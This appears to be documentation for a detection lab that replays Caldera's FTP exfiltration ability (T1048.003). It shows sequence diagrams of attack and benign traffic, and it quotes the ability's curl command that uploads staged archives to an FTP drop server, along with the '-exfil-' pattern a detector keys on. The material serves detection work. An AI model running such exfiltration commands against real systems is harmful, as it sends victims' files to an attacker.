# Mechanism: Caldera "Exfil Compressed Archive to FTP Server" (T1048.003)

**Who is who:** the attacker is the lab's `generator` service, a Caldera agent stand-in that runs the ability's shell command (curl); the victim is the `victim` service, an FTP server (ProFTPD) standing in for the adversary's drop server. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as Agent host (curl)
  participant F as FTP server (ProFTPD, TCP 21)
  A->>F: USER caldera / PASS
  F-->>A: 230 logged in
  A->>F: EPSV
  F-->>A: 229 passive port
  A->>F: STOR 20261205HHMMSS-exfil-<paw>-staged.tar.gz
  A->>F: archive bytes on the data connection
  F-->>A: 226 Transfer complete
```

Caldera's Advanced Thief adversaries stage files, compress them, then run this ability. Its linux command is `curl -T <archive> ftp://<server>/$RemoteName` where RemoteName is `$(date '+%Y%m%d%H%M%S')-exfil-<paw>-<basename>`; the Windows command uploads the same name with FtpWebRequest. A detector keys on the FTP STOR command whose argument holds `-exfil-` after a 14-digit timestamp.

## attack.pcap

```mermaid
sequenceDiagram
  participant A as generator (curl)
  participant F as victim (ProFTPD)
  loop 2 operations
    A->>F: STOR <ts>-exfil-<paw>-staged.tar.gz
    F-->>A: 226
  end
```

## benign.pcap

```mermaid
sequenceDiagram
  participant C as generator (curl)
  participant F as victim (ProFTPD)
  C->>F: LIST, RETR readme.txt
  C->>F: STOR notes-2026-12.txt, STOR backup-20261205.tar.gz
  F-->>C: 226 each
```

## References

- [T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/)
- [Caldera stockpile ability d754878c](https://github.com/mitre/stockpile/blob/master/data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml)
